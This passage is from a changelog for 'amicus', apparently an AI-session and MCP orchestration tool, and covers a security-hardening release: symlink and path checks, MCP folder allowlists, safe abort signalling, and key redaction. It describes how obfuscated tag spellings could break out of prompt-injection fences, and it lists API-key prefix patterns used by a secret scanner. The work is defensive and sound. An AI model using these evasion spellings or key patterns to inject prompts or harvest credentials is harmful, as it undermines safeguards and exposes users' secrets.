  before; a run in which no repair fails is unchanged. (#309)
- **The findings repairs of a seat healed at double its output budget now run at that budget.** They
  used to run on the run's own engine at the original budget, so a review that was cut again at the
  doubled budget tended to lose its repairs to the same limit and its findings with them. They now
  run on one engine of their own, started at the doubled budget and verified exactly as the retry's
  engine is (started only when such a seat needs a repair, shared by every such seat in the run,
  closed after the last repair); their cost estimate and spend-ledger rows use the doubled budget.
  If that engine does not start or cannot be verified, the repairs run on the run's own engine as
  before, and the `findings-lost` notice, if the seat ends there, says so and why (`… its repairs ran
  on the run's own engine, started at 32000, because the repair engine at 64000 did not start: …`;
  `data.repairEngineRefused`). Repairs of every other seat are unchanged. A repair whose estimate at
  the doubled budget `--max-cost` cannot fit (nothing launched or billed) is launched once more,
  as the same attempt, on the run's own engine at the original budget, with a `Note:` that does not
  change the exit code, so a tight `--max-cost` never costs a repair that would have run before;
  that seat's later repair goes straight to the original budget. The `findings-lost` notice, if the
  seat ends there, says per attempt where it ran (`… ran on the run's own engine, started at 32000,
  because --max-cost had no room for its estimate at 64000`) and `data.repairs[]` carries each
  attempt's `outputBudget`. The same notice no longer
  says `its repair ran` when no repair ran (it says `no findings repair ran` and records no repair
  budget), and a repair the pre-launch cost estimate refused now reads `<run>-p<N> was refused before
  launch: --max-cost had no room for its estimate` with the `raise --max-cost` remedy and
  `refused: 'max-cost'` in `data.repairs[]`, instead of `returned no leg`; when one of a seat's two
  repairs ran and the other was refused, the notice reads `one findings repair failed and the other
  was refused before launch: …` rather than `both findings repairs failed`. (BACKLOG B-CL-22,
  B-CL-29, B-CL-30)

### Known limits of this release

- **Three advisories against `cross-spawn` 7.0.6 are open in the locked production tree, and this
  release does not clear them.** They are GHSA-ghv9-86vm-4v8m (critical), GHSA-m6qr-m48x-3xhh (high)
  and GHSA-w3gc-668g-rf8f (high), published between 2026-12-01 and 2026-12-04: on Windows, crafted
  arguments or a crafted command name can inject a command when a batch file is spawned. The engine
  SDK (`@opencode-ai/sdk`) pins `cross-spawn` at exactly 7.0.6 in every version published so far,
  the newest included, so no version of it that amicus could move to carries the fix; 4.17.0 shipped
  the same dependency tree. The SDK uses it to start the engine, and amicus hands that start the
  command name `opencode` and three arguments it builds itself (`serve`, a hostname that is
  `127.0.0.1` unless a caller inside amicus sets one, and a port number). That reading of the code
  found no way for text from a project, a briefing or an MCP call to reach those arguments; it was
  read, not tested. An `overrides` entry in amicus's own `package.json` would not help an installed
  amicus: npm applies overrides from the root project only, so `npm install -g amicus` and
  `npx amicus` would still resolve the SDK's pinned 7.0.6. Publishing an `npm-shrinkwrap.json` could
  reach installs and was not evaluated for this release. amicus will move to a fixed SDK when one is
  published (BACKLOG B-ENG-7).

## [4.17.0] - 2026-12-05

A hardening release for paths, project configuration, MCP calls and the processes amicus starts:
amicus now checks a path it takes from a project tree, an MCP call or its own records before using
it, loads a project's own engine configuration only when the project is trusted, keeps MCP calls
inside the folders they may use, and signals on abort only a process it recorded starting. Several
of these change behaviour you can meet; each such entry carries an **Upgrade note**. The council
and session-index lanes add the `lateError` rider, the reasoning-only notes and `doctor` warning,
gateway-aware seating, and an absolute project path in the session index.

### Security

- **`amicus abort` and `amicus_abort` signal only a process amicus recorded itself.** When amicus
  starts a session, a fan-out wave, a wave's own engine or a council run, it records that process in
  the user-level amicus folder (`process-records`, beside the session index; `AMICUS_CONFIG_DIR` moves
  it). An abort that has to stop a process signals the recorded one, never a process id written in the
  run's own files; when the two differ, the result says the file's value was ignored. The record is read
  again immediately before each signal. Nothing is signalled, and one sentence says why, when the
  recorded process has exited; when a process with the recorded id is running but the record was made
  during an earlier start of the machine or on another machine, so amicus cannot confirm it is the one it
  started; when the process id now belongs to another process (Linux); or when the record has not been
  refreshed by its process for more than 24 hours. A record made during an earlier start of the machine
  or on another machine is kept until it is 24 hours old and never signalled. The machine is identified
  by a random token amicus creates once per machine and user in a local folder that sync does not carry
  (copying or syncing that folder defeats the check; `AMICUS_MACHINE_TOKEN_DIR` moves it), and the start
  of the machine by the kernel's boot id on Linux and by the boot time elsewhere. The host name decides
  nothing. A process the MCP server starts gets its own launch record, which never replaces another and
  goes when that process exits or records itself (only once it owns the session or run; a start, resume
  or continue, once it holds the session's lock); the server refreshes it while the process runs. An abort
  stops every process amicus has confirmed for the id and lists each once; a record for the id that cannot
  be used safely is reported, so aborting a session resumed while its original was still running stops both, or
  the original alone when the resume could not take the lock. Continued sessions are recorded too. If
  amicus cannot write a record when a run starts, it says so then, and names the folder kind it could
  not use. **Upgrade note:** a run started by an earlier
  version has no record. Aborting it still marks it aborted, which a running session sees and stops on,
  but amicus sends no signal and says that it has no record of the run's process; if that process is
  still running, end it yourself (Task Manager on Windows, Activity Monitor or `kill` on macOS and Linux).
- **`amicus abort <waveId>` now waits out the grace period and then stops the wave's process.** Like
  `amicus_abort`, a command-line abort of a fan-out wave marks the wave and its legs aborted, waits up to
  the grace period (5 s, `AMICUS_ABORT_GRACE_MS`), then stops the wave's recorded process and the engine
  the wave started, if they are still running. Before, it marked the wave and returned at once.
- **MCP tool arguments are passed to amicus as values and can no longer be read as options.** Each
  value reaches the amicus process an MCP tool starts as one `--name=value` argument, or the call is
  refused before anything starts.
- **Over MCP, pack values are checked against the same rules as direct arguments** (the Changed entry
  "Over MCP, a pack whose values are not of the documented type" says what is refused).
- **Amicus starts the programs it depends on from their installed locations.** On Windows every
  amicus process looks programs up on PATH only, and the processes it starts inherit that rule; the
  MCP server starts each amicus process with the Node binary that runs the server itself. On
  Windows, amicus does not start the engine when the folder it is run from (the process's own working
  folder, not `--cwd` or an MCP `project`; under the MCP server, the server's own folder or
  `AMICUS_PROJECT_DIR`) holds a file named like the engine program (`opencode`, or `opencode`
  followed by a dot and anything, such as `opencode.cmd`), and says why; the configuration files
  `opencode.json` and `opencode.jsonc` do not stop it. When a folder holds a file named like another program amicus uses, amicus says so on
  stderr, once for that folder. These protections apply once amicus itself is running; how another
  application starts amicus is outside them. The MCP registrations amicus manages are updated the
  next time registration runs (an install, an upgrade or `amicus init`), and a `claude` launcher
  that is a script is registered through the Claude Code configuration file.
- **A council pointer that names a network or device path is refused before any filesystem
  call.** `status`, `abort`, `watch`, `list`, `pack save --from-run`, the MCP status, wait, abort and
  list tools and the Council Workspace now judge the run directory a pointer file records by its text
  first, so a pointer naming an address that does not answer no longer makes these readers wait. A run directory on a network
  share or device path (`\\server\share\…`, `//server/share/…`, `\\?\…`, `\\.\…`) is now refused
  with no filesystem call unless the project itself lives on that same share, whose runs keep
  working. A project opened as a mapped drive (`Z:\proj`) in one session and by its share name
  (`\\server\share\proj`) in another does not see the runs recorded under the other spelling. A drive
  letter passes the text check even when it is a mapped network drive (your own mapping), so a
  disconnected one can still stall a reader. On macOS a run directory under `/net` (an automount map)
  is refused unless the project is under the same `/net/<host>`; that rule comes from reading the
  macOS defaults and was not measured on a Mac. On Linux only the Windows-path rule applies.
- **Links are looked at before they are followed, and amicus works only on the path it checked.**
  A path amicus takes from a file in the project tree (a council pointer's run directory, a stage's
  directory in `run.json`, a session, wave or leg id, a resumed session's `filesRead` entry) is
  resolved by amicus itself, one directory at a time, each link looked at before it is stepped
  through; amicus then reads, writes and deletes only at the path it reached, and no longer hands the
  recorded text to the system's own path resolution, which could reach a different directory than
  the one checked. On the way to the sessions directory or a run directory (the project's `.claude`,
  its sessions directory, the run directory itself) a link is followed only when its target is local
  by the same text check (and, for the sessions directory, only when the folder it leads to is inside
  the project: see the entry on the sessions folder below); a link to another machine (or into macOS
  `/net`) is refused without being followed, and a directory on the way that cannot be listed is
  refused too. Below a run directory or the sessions
  directory amicus creates no links, and it follows none there, wherever one points. A reader refuses
  a run directory that holds a link (the Council Workspace names the entry), and a command that opens
  a session through one stops with a message naming it (replace it with the real file or directory).
  A council run (`council run`, MCP `amicus_council_run`) and MCP `amicus_verdict` with an
  `outDir` resolve their run directory the same way before they create or write anything, and
  refuse one that holds a link in it, in its `_scratch`, or in the `.claude` and sessions
  directories below them, naming the entry. A run directory that does not exist yet is created below
  the directory amicus reached, and an `outDir` (or an `--out-dir` of a run without a local tool)
  that reaches a folder outside the project through a link is refused. Each file a run then writes
  into its run directory is checked again as it is written: the briefing, the reviews, the provisional
  tally, the debate and chair files, `report.html` and `events.jsonl` are refused, not written through,
  when one has become a link; `run.json`, `tally-input.json`, `tally.json` and `verdict.json` are
  written by a rename, which replaces a link instead of following it. The same check applies to every
  file amicus writes in place into an existing session, wave or leg directory: the conversation, context
  and summary files, the session lock and, for the MCP tools, the child's `debug.log` and briefing files;
  `metadata.json`, `progress.json` and `wave.json` there are written by a rename, which replaces a link
  name (on Windows a rename onto a directory link fails instead) and never writes through it.
  A `debug.log` that is refused leaves that child without a log file, and the tool result says so in
  one line. This covers a run's `run.json`,
  `events.jsonl`, briefing, tally and verdict files,
  `report.html`, its artifacts, a session's directory and the files read from it, `amicus doctor`'s
  orphaned-tmp check and the files its `--fix` deletes, and `amicus resume`'s check for changed
  files. A session, wave or leg id read from a file is used only when it is a plain session id, and
  every name on the way must be one its directory lists under that exact name (another letter case
  takes the listed spelling; a short name, a stream or a reserved device name is refused). A refused
  leg is one row of `amicus status` that says so, and `amicus abort` skips and names it without
  writing. Each refusal now says why: a spelling the folder does not store, a name Windows reserves,
  a directory that cannot be listed. When `.claude` or the sessions directory is a link, the session
  paths amicus prints (for example a `--json` document's `sessionDir`) are the link's target. The
  project directory itself may be reached through a link, and a project kept under OneDrive is not
  affected (cloud placeholders do not read as links; measured on Windows).
- **Use a dedicated `--out-dir` (MCP: `outDir`).** An existing one, `.` included, is refused when it holds any
  link, even an unrelated one such as a `node_modules` junction; choose an empty folder, or one only amicus writes to.
- **A run or session file that has a second name on disk (a hard link) is refused,** naming it, and
  is not written; delete it (or choose a dedicated `--out-dir`).
- **An `--out-dir` outside the project typed in a short (8.3) spelling is refused** with the spelling
  message (for example `%TEMP%` on Windows when your user name is longer than 8 characters or holds
  a space). Type the folder's full name.
- **A project reached through a link to a network share has its runs refused.** Open the project by
  its local path, or by the share's own path.
- **A project opened through an 8.3 short spelling sees its own runs.** amicus places the project's
  real path with the system's own long spelling (`C:\Users\RUNNER~1\...` becomes the full folder name),
  so a run recorded with the long spelling is no longer refused as lying outside a project whose
  working directory, or TEMP, is spelled short. A project on a mapped drive keeps its drive letter. A
  run recorded through a short spelling and read through the long one is still refused (the walk
  accepts only names a folder lists); open a project the same way each time.
- **Correction to the 4.4.0 pointer-fence entry.** It said these readers "resolve and check
  containment before touching the filesystem at all". For a network path the resolve was itself the
  touch: it reached the network before containment was decided. The text check above now runs
  before any filesystem call.
- **The Council Workspace no longer shows a raw run directory or an OS error message for a run it
  cannot open.** Its run list, run detail, artifact reads and "Open report" go through the same
  fence. A run whose directory cannot be read shows `run dir unreadable (<code>)` (for example
  `ENOENT`) without the directory. A recorded value that is not text no longer breaks the run list.
- **`amicus pack save --from-run` goes through the pointer fence and keeps only a plain template
  name.** A pointer the other readers refuse is now refused here as `Session <id> not found`, with the outside-run hint when the
  pointer names a directory outside the project, and no pack is written. The briefing template a run
  or fanout wave records is copied into the pack only when it is a plain template name; anything
  else (a path) is dropped with a fixed warning. The 4.4.0 pointer-fence entry did not cover this
  command.
- **A template path that names a network or device location is refused.** A briefing template can
  come from `--template`, a pack file or a run; a value naming `\\server\share\…`, `//server/share/…`,
  `\\?\…`, `\\.\…` (or `/net/…` on macOS) is refused before anything is read, whoever supplied it.
  Built-in names, names in your template store and local paths work as before. A template you kept
  on a network share is refused too: copy it to a local path (or into your template store). When a
  pack's template does not resolve, validation now says so without repeating the value.
- **A council run's `run.json` can no longer point `status` or `abort` at another directory.**
  Status (the CLI, the MCP status and wait tools, the Workspace's live view) reads a running
  stage's wave and leg records from the directory that stage records, and abort (the CLI, the MCP
  tool, the Workspace's Abort button) marks them. Only the run directory itself and its `_scratch`
  directory (where judge, debate and re-vote legs run) are followed now; any other value is ignored.
  This also corrects the 4.4.0 entry's "nothing is read or written from the escaping directory",
  which did not hold for this field.
- **A path an MCP tool call supplies is judged by its text before any filesystem call.** The
  `project` argument of every tool, and `amicus_council_run`'s `briefingFile` and
  `claudeReviewFile` and the `pack` argument, were handed to the filesystem (or to the engine)
  before the project-root allowlist decided. A network, device or macOS `/net` path is now accepted
  only when it lies, by text, under an allowed root (home, cwd, temp, `AMICUS_PROJECT_DIR` or
  `AMICUS_PROJECT_ROOTS`, the client's root); a local path is unaffected. A root listed as a mapped
  drive does not admit the same share spelled as `\\server\share\…`: list that spelling too. Paths you
  type on the command line (`--cwd`, `--project`, `--out-dir`) are not subject to this allowlist.
- **Abort signals a recorded process id only when it is a valid target.** A council run's
  `run.json` `pid`, its `spawn.pid`, and a session's `metadata.json` `pid` are files in the project
  tree. A value that is not a whole number above 1, or that names amicus's own process or its
  parent, is no longer signalled; `amicus abort` and `amicus_abort` say so in a fixed message, and
  status treats such a record as one with no pid. A liveness check (which sends no signal) needs only
  a whole number above 1, so amicus's own process may still be checked; lock files are checked the
  same way.
- **`amicus resume` looks only at files inside the project when it checks for changes.** A
  session's recorded `filesRead` entries that are absolute or climb out of the project are ignored.
- **Control, bidi and invisible characters in a run's own files no longer reach the council
  surfaces.** `amicus status`, `amicus list` (council rows), `amicus watch` (the table, the plain
  milestone lines and `--json` event lines), `amicus_status`, `amicus_list` (council rows), the
  Workspace run list and the Workspace fold printed strings from `run.json`, `briefing.md`,
  `events.jsonl` and the chair's output as written. A string holding a
  control character (newline, tab and escape included), a bidi control, a line or paragraph
  separator, an invisible format character or a Unicode tag character now goes through the house
  sanitizer, as one line: on the CLI and in the Workspace with no length cap, and over MCP, as the
  Fixed entry on the MCP readers says, at most 800 characters with every `<` written as `&lt;` (the fold's chair text keeps its line breaks, and fold
  markers are removed after cleaning, so a hidden one cannot reappear); zero-width joiners stay, so
  names and most emoji are unchanged, but the England, Scotland and Wales flags, built from tag
  characters, lose them. An ordinary string is unchanged byte for byte, and words are never
  rewritten. A `runDir` holding such a character is reported as `null`. Errors and
  warnings from `pack save --from-run` that quote a run's values are cleaned the same way.
- **Not covered by the pointer, path and council-text entries above.** `amicus status` and
  `amicus watch` of a plain (non-council) session still print a session's own `metadata.json`
  strings as written (`amicus list` and `amicus read` now clean them: see the entry on `amicus
  list`, `amicus read` and `amicus abort` below). The Workspace's detail panels show `run.json`, tally and verdict prose without removing
  bidi controls (as text, never as markup). Every macOS rule above comes from reading and was not
  measured on a Mac. WebDAV forms (`\\host@SSL\…`) are refused by their text, but behaviour with the
  Windows WebClient service running was not measured.
- **The outbound fences neutralize every spelling of their own tags.** In text embedded in a
  `<council_briefing>` or `<previous_conversation>` fence, the `<` that opens a tag of either name
  now reads `&lt;`, whatever follows it: attributes (including ones holding `<` or `>`), a trailing
  slash, a nested tag, any case, or no closing `>` at all. A reading model may read through
  characters an HTML parser would not, so the tag is recognised the way a normalizing reader
  would see it: any run of Unicode control, format, nonspacing or enclosing mark, separator,
  unassigned or private-use characters (zero-width characters, bidi marks, soft hyphens, C1
  controls, all whitespace, the default-ignorable Hangul fillers and the braille blank) may sit
  around the `/` and between the name's letters, and full-width or other compatibility forms of
  `<`, `/` and the letters count (NFKC). A character that renders as a visible glyph (a letter of
  any script, a spacing mark, a digit, punctuation, a symbol) between them means a reader sees no
  tag, and is left alone. Accepted residual: a name spelled with look-alike letters of another
  script (a Cyrillic or Greek letter for its Latin twin) is not recognised and stays unescaped.
  Nothing else is rewritten, and markup outside the house vocabulary
  (`a </b> c`) or a longer name (`</council_briefingx>`) is left alone. Pinned by property tests
  over a generated hostile corpus (nesting to depth 4, every such character at every position of
  a tag), judged by the module's grammar and by an independent strict reader that keeps only `<`,
  `/` and the name's characters, with a per-category sweep and a named table of the
  visible-glyph exemptions, and by
  idempotence tests. Still a soft boundary: it removes the literal tag, and the fence's preamble
  remains the protection. (#206 round 4, C1)
- **The inbound `<untrusted_sidecar_output>` fence escapes its own tag inside the body.** The `<` that opens any tag of that name now reads `&lt;` before fencing, by the same
  rule as the outbound fences, on every channel that fences (`amicus read`, the foreground summary
  echo, and the MCP read and council tools); the fenced output holds only the fence's own two tags.
  Other text is emitted byte for byte, no `>` is rewritten, and fenced council JSON still parses:
  only a value holding such a tag differs. Same soft-boundary disclosure as the outbound fences.
  (B-SEC-4)
- **A death reason's session clause no longer carries a provider key id.** A `retry` status
  message and a failed status probe's detail now pass through
  `redact-provider-error.js :: redactProviderError` before they are truncated, on both no-output
  backstop sites and on `RETRY_BEYOND_DEADLINE`, so the run document, `metadata.json` and the
  error log line carry `<redacted>` for a `/keys/<id>` or key-query id. 4.12.0's "redacted from
  death reasons" held only for the assistant message's error and the engine-log excerpt.
  (#263 B1)
- **The poll-failure death reason is redacted too.** `Polling failed N consecutive times: …`
  carries the SDK's own error text, which now passes through the same redactor. (#263 B1)
- **The engine-log excerpt in a death reason is redacted before it is cut to 200 characters.** It
  was cut first, so a key id that the cut landed inside kept a fragment shorter than the
  redactor's 32-character floor, and that fragment survived into the reason.
- **A fanout leg that fails routing redacts its error message** with the same redactor, so no
  field of a routing result can carry a key id into the leg's run document. The text is
  amicus-authored today; this keeps that true if it changes. (B-SEC-5)
- **Bare vendor keys are redacted from provider error text.** The key shapes the repo's own
  secret scanner refuses (`sk-or-`, `sk-ant-`, `sk-proj-`, legacy `sk-` with 32 or more
  alphanumerics, `AKIA`, `ghp_`, `AIza`) are replaced by `<redacted>` wherever amicus redacts a
  provider error, before any truncation, whatever text precedes the key (a URL-encoded `=`,
  `Bearer`, an ANSI colour code, a timestamp). For the three prefix shapes whose scanner pattern
  is short or hyphen-friendly (`sk-or-`, `sk-ant-`, `sk-proj-`), a match is redacted only when the
  text after the prefix looks like key material: a run of 12 or more letters and digits holding a
  digit, or 20 or more characters mixing a digit, an uppercase and a lowercase letter. Nothing
  looser: measured refusal texts, request ids, git shas, base64 blobs, ordinary hyphenated words
  that merely contain a key prefix, and a bare mention of a prefix such as `sk-or-v1` pass byte
  for byte. Measured residual: a short (48-character) `sk-proj-` tail fails the key-material test
  about 3 times in 10,000. The shapes now live in one module, `utils/secret-patterns.js`, which
  `scripts/check-secrets.js` also reads. (owner decision, 2026-12-03)
- **The secret scanner and the redactor know four more key shapes.** OpenAI service-account
  (`sk-svcacct-`) and admin (`sk-admin-`) keys, xAI (`xai-`) keys and Groq (`gsk_`) keys: the
  prefix followed by 40 or more of `[A-Za-z0-9_-]`. That length is a conservative assumption, not
  a vendor-published format. The commit-time scanner refuses them, and the redactor masks them
  under the same key-material test as `sk-or-`, so a long hyphenated identifier after one of these
  prefixes is left alone. Because those formats are assumptions, not vendor-verified, a key of
  one of them with fewer than 40 characters after its prefix is NOT matched, by either the scanner
  or the redactor. Also still NOT matched: GitHub tokens other than `ghp_`, other vendors'
  formats, a `/keys/<id>` that is JSON-escaped or percent-encoded, and ids of 31 characters or
  fewer. (owner decision, 2026-12-03)
- **Two engine error-body log lines are redacted.** The `promptAsync returned error` and
  `getMessages: SDK response had no data array` log lines carry the engine's error body, and now
  pass the final string they log through the same redactor (a non-string message is serialized
  first, then redacted, and a body that cannot be serialized logs `[unserializable error]`
  instead of throwing; an empty body is logged as it was); an MCP-spawned run persists both in
  its session `debug.log`.
  (lane sec review M3)
- **Over MCP, amicus reads a named file only from a folder the client opened, a listed folder or the
  temp folder, and not through a link.** amicus_council_run's `briefingFile` and `claudeReviewFile`,
  a `pack` given as a path to amicus_start, amicus_fanout or amicus_council_run, and a template path
  named inside such a pack (`briefing.template`) must lie, by their real location, inside a root the
  MCP client declared, a folder listed in `AMICUS_PROJECT_ROOTS`, or the operating system's temp
  folder. The call's project counts too when it lies in one of those, in `AMICUS_PROJECT_DIR`, or in
  the folder the MCP server was started in. None of these counts when it is the home folder or holds
  it (the refusal says so when such a root was set). The file is resolved one directory at a time from
  that folder: no directory on the way below it, and not the file itself, may be a link or junction;
  it must be a regular file with a single name on disk; and amicus reads it (or hands the engine) at
  the path it reached. Anything else is refused with a sentence that names the allowed places and how
  to add one, without repeating the value. **Upgrade note:** a host that declares no folders and starts
  the MCP server outside the project now needs these files in the temp folder or in a folder listed in
  `AMICUS_PROJECT_ROOTS`, and so does a host that starts the server in the home folder (there the
  project is accepted, but a source that is or holds home does not count for these files); a file
  kept behind a link must be named by its real path; a missing `claudeReviewFile` is refused before
  the run starts. The command line (`--prompt-file`, `--claude-review`, `--pack`, `--template`) is
  unchanged.
- **amicus's sessions folder stays inside the project.** A project's `.claude` or
  `.claude/amicus_sessions` may still be a link to another folder of the same project, but one that
  leads outside the project is refused, for every command and MCP tool that reads or writes sessions
  or council pointers, before anything in the target is looked at; the message names the entry and
  says the sessions folder must be inside the project. The user's home folder (the store the MCP
  server falls back to without a project) keeps a `~/.claude` linked elsewhere, as before.
  **Upgrade note:** a project whose `.claude` links to a folder outside the project (for example one
  `.claude` shared by several clones) now has no usable sessions folder; replace the link with a real
  directory, or point it at a folder inside the project.
- **An MCP `project`, and the root an MCP client declares, are not looked at before their path is
  checked.** The MCP server no longer asks the system whether either exists or where it really lies
  before amicus has walked it one directory at a time, following a link only when its target is local
  by its text; for a `project` the allowed-roots check then judges the folder reached. A `project`
  that cannot be resolved (a folder on the way that cannot be read) is refused instead of being judged
  by its spelling; one that does not exist falls through to the next source, as before
  (`AMICUS_PROJECT_DIR`, the client's root, the server's folder). The project is then used at the
  folder the walk reached: for a project reached through a link to a local, allowed folder, sessions,
  pointers and the spawned process's folder are recorded under the link's target, and `amicus list
  --all` shows such a project once. A folder on the way to the client's root that cannot be listed is
  judged without its listing; a client root that cannot be checked at all is not used, and amicus says
  so once, in its log and as a notice on the next tool result. A plain local project and a project on
  a share listed in `AMICUS_PROJECT_ROOTS` work as before.
- **`amicus list`, `amicus read` and `amicus abort` print values from session and run files without
  control or bidi characters**, as `status` and `watch` already did. Every `--json` output that can
  carry such text (`list`, `read`, `status`, `abort`, and the `watch` and `--follow` event lines) writes
  bidi and invisible characters as JSON escapes, so the output stays valid JSON and parses back to the
  same values. Over MCP, amicus_read puts the metadata it shows (mode `metadata`, and the model and
  reason given for a failed session with no summary) inside the untrusted-output fence, like the
  summary, and a briefing that cannot be read is reported by its error code only. **Upgrade note:** a
  caller that parses amicus_read `metadata` output as JSON now takes the text between the fence's
  notice and its closing tag.
- **Wave records: status and read report a bounded list; abort and retry act on every leg up to a
  ceiling.** amicus_status and amicus_read inspect at most 64 wave records and list at most 256 legs
  in one call (more when `AMICUS_FANOUT_MAX_LEGS` sets the fan-out cap higher), and say when they cut
  (`legsCut: true`). `amicus abort`, amicus_abort and `--retry-failed` act on every leg a wave lists,
  up to 4096 legs (and 64 sub-waves for a council run); a record over that is refused before anything
  is changed. The list an abort returns holds at most 256 ids, with the cut and the true count given.
- **Over MCP, a `project` must lie in a folder the client opened, `AMICUS_PROJECT_DIR`, the folder the
  server was started in, a listed folder or the temp folder.** An agent-supplied `project` (or cwd) is accepted only when its
  real location is in, or below, a root the MCP client declared, `AMICUS_PROJECT_DIR`, the folder the
  MCP server was started in (even when that is the home folder), a folder listed in
  `AMICUS_PROJECT_ROOTS`, or the temp folder; anything else is refused with a sentence that names those
  places. The home folder as such no longer counts. With no `project` argument the default (the
  client's root, `AMICUS_PROJECT_DIR`, the server's folder, the home folder) is unchanged, and so is
  the command line. **Upgrade note:** to pass a project elsewhere, add its folder (or a folder above
  it) to `AMICUS_PROJECT_ROOTS` in the MCP server's environment.
- **Over MCP, a session in another project is reached by id only when that project is in an accepted
  folder.** When a session, wave or fan-out leg is not in the call's project, amicus looks its id up in
  the user-level session index (`sessions-index.json`). Over MCP, the project the index names is now
  judged exactly like a `project` argument (its real location must be in, or below, a root the client
  declared, `AMICUS_PROJECT_DIR`, the folder the server was started in, a folder listed in
  `AMICUS_PROJECT_ROOTS`, or the temp folder); otherwise amicus_read, amicus_status, amicus_wait,
  amicus_abort and amicus_resume answer as they do for an id that does not exist, and the legs of a wave
  are read and aborted the same way. amicus_resume starts its child in the project it judged. Everything
  the MCP server starts inherits its marker (`AMICUS_UNDER_MCP_SERVER=1`): the amicus processes it
  launches, the Workspace window it opens, the engine those processes start, and any shell or `amicus`
  command a model runs there; none of them uses the index, so `amicus status`, `read` or `abort` run
  there reach only sessions in their own project. In your own terminal the command line is unchanged:
  any indexed session is still reached by id. **Upgrade note:** to reach a session in another project
  over MCP, pass that project as `project`, or add its folder (or a folder above it) to
  `AMICUS_PROJECT_ROOTS` in the MCP server's environment.
- **Over MCP, a filesystem root is not a folder that allows projects or file reads.** The folder the
  MCP server was started in, `AMICUS_PROJECT_DIR`, an `AMICUS_PROJECT_ROOTS` entry and a root the MCP
  client declared count as such a folder only when they are not a filesystem root (`/`, a drive root
  such as `C:\`, or a network share root), judged by their real location as Node's native realpath
  reports it: a link to a root is a root, and a drive that stands for a folder (a `subst` drive, when
  realpath reports that folder) is that folder. A volume mounted on a folder (`/Volumes/USB`, a Linux
  mount point, an NTFS mounted folder) is not a filesystem root to amicus and counts like any folder. A
  source left out is named once in the server's log and on the tool result, the refusal it explains
  included. With no `project` argument the default project is the first of `AMICUS_PROJECT_DIR`, the
  client's root, the server's folder and the home folder that is not a filesystem root (a server
  started in `/` already used the home folder); when all of them are roots, the call is refused and
  says to set `AMICUS_PROJECT_DIR`. **Upgrade note:** a host that starts the MCP server in a filesystem
  root and declares no folder now refuses a `project` outside the temp folder; an
  `AMICUS_PROJECT_ROOTS` entry or `AMICUS_PROJECT_DIR` that is itself a filesystem root (for example
  `D:\`) no longer allows projects or file reads anywhere on that volume. Declare the project folder as
  a client root, or list the project folder (or a folder above it, below the root) in
  `AMICUS_PROJECT_ROOTS` in the MCP server's environment.
- **A file inside a session, wave or council run folder is read only when it is the plain file amicus
  wrote.** A link in those folders was already refused before this release: every reader reaches its
  folder through the session or run folder checks, which refuse a folder holding a link and say so in
  one sentence (for example `The project's .claude/amicus_sessions/<id>/summary.md is a link inside
  amicus's sessions directory, where amicus creates no links and follows none.`); that is unchanged.
  Each read now also checks the file itself, through one helper used by every reader of these files
  (amicus_read and the other MCP tools, `amicus read`, `list --search`, `resume`, `continue`,
  `status`, `abort`, `watch`, `fanout --retry-failed`, `pack --from-run`, the council run state
  and the Council Workspace): a file that shares its contents with another name on disk (a hard link),
  that is not a regular file (a FIFO, a socket, a directory), or that became a link after the folder was
  checked, is not read and counts as missing, and one sentence says so for each file and reason (on the
  terminal, in a `--json` document's `notices`, on the MCP tool result, and as the error of a
  Workspace panel). Where the system supports it the file is opened without following a link and
  without waiting on a FIFO, and the opened file must be the one that was checked; a file that amicus
  itself replaced in that moment is checked again, and one that keeps changing is not read: a reader
  that reports errors reports it as one, and a reader that treats an unreadable file as absent (a
  status poll, the leg list of `fanout --retry-failed`, the abort of a wave's legs) skips it that
  time. The session lock and the files amicus writes in place there (the conversation, context and
  summary files, `debug.log`) get the same check before they are opened: a FIFO, a socket, a device or
  a directory at the name is refused with a sentence naming it, and on Linux and macOS they are opened
  without waiting on a FIFO. A record amicus is about to update (`run.json`, a session's or wave's
  `metadata.json`, `progress.json`) that is refused or keeps changing is not updated: the write fails
  with an error instead of starting an empty record. **Upgrade note:** a session or run folder copied so
  that its files share their contents with the original (made with `cp -al` or `rsync --link-dest`)
  now reads as if those files were missing: `amicus read` then says `No summary available` and prints
  one notice per file naming it, and a run or session update there fails with the same reason. Copy the
  files in as plain files instead (`cp -a`, or `rsync` without `--link-dest`).
- **A path longer than the system can open is refused by its text.** Before any lookup, a path
  longer than the platform's own limit (32,767 characters on Windows, 4096 bytes on Linux, 1024 bytes
  on macOS and other systems, 255 characters in one name) is refused; an MCP path argument gets a
  sentence that names the argument and not its value. Checking a path that passes no longer does work
  that grows with the square of its length for the parts that do not exist; each folder that does exist
  is still checked with the whole path up to it, so a very deep existing tree costs time that grows with
  its depth times its length (amicus's own string work alone, measured on Windows with a model
  filesystem: about 0.15 s for 2,000 nested folders and 9 s for 16,000; the file system's own lookups
  come on top).
- **The start notice for a council run folder outside the project prints a command only when it can
  show the folder and id safely.** Otherwise it prints no command and says to address the run with the
  `--out-dir` it was launched with, as the other notices for such a run already did.
- **The summary printed by `start`, `continue` and `resume`, the report printed by `fanout`, and
  the folder `council run` prints are cleaned for the terminal.** Without `--json`, control, escape
  and bidi characters are removed from that text before it is printed, as `amicus read` already did.
  A line with none of them is printed as it was; Windows line ends (CRLF) become plain line ends; and a
  line that holds one of them, or an invisible character such as a soft hyphen or a zero-width space,
  is printed as one line with its runs of spaces and tabs collapsed to single spaces, so indentation on
  that line is lost.
- **A council abort acts only on the legs it counted.** A sub-wave whose legs could not be counted (the session door refused it, or its `metadata.json` was refused by the session reader, could not be read, is not a JSON object, or has no list of legs) is not marked aborted, nor are its legs; it is named with the reason in the abort's skipped list (`Skipped, not written: …` on the CLI's stderr, `refused` from `amicus_abort`, the id shown only when it is a valid task id), and the run itself is still marked aborted. A sub-wave with no record yet, or with an empty list of legs, is handled as before.
- **`amicus abort <wave>` and `amicus_abort` on a wave name every leg they could not abort because its record could not be read.** A leg whose `metadata.json` is refused by the session reader, cannot be read, or is not a JSON object is counted with the skipped legs and named with the reason (`Skipped leg <id>: …` on stderr, with or without `--json`; a `refused` line from `amicus_abort`), never with the file's contents, within the same listing cap.
- **A council run's `--out-dir` (or `outDir`) outside the project is refused with a sentence that says so.** The refusal names a link only when the path left the project through one; otherwise it says the folder does not lie inside the project. On macOS, an absolute path that spells the project folder with its ASCII letters in another case (this out-dir, and any other path amicus places inside a trusted folder) is treated as inside it when amicus has confirmed, on the project folder itself, that those letters' case is ignored there; any other character, a non-ASCII letter included, must match exactly. Otherwise, and always on Linux, such a path is still refused.

### Added

- **`--json` documents carry the project-configuration and council-member notices.** The run
  document of `start`, `continue` and `resume`, the `council run` document and the error envelope
